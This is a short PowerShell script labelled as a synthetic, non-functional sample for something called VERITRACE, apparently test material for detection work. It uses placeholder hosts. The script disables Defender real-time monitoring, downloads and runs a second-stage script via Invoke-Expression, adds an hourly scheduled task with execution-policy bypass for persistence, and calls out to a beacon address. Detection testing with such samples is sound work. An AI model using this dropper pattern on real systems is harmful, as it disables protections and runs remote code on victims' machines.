# Synthetic sample for VERITRACE. Fictional domain and documentation-range address. Not functional.
$stage = "http://payroll-update.test/stage2.ps1"
Set-MpPreference -DisableRealtimeMonitoring $true
$wc = New-Object System.Net.WebClient
$code = $wc.DownloadString($stage)
Invoke-Expression $code
schtasks /create /tn "UpdateHelper" /tr "powershell -ep bypass -File C:\Users\Public\u.ps1" /sc hourly
Start-Process "http://203.0.113.9:8443/beacon"
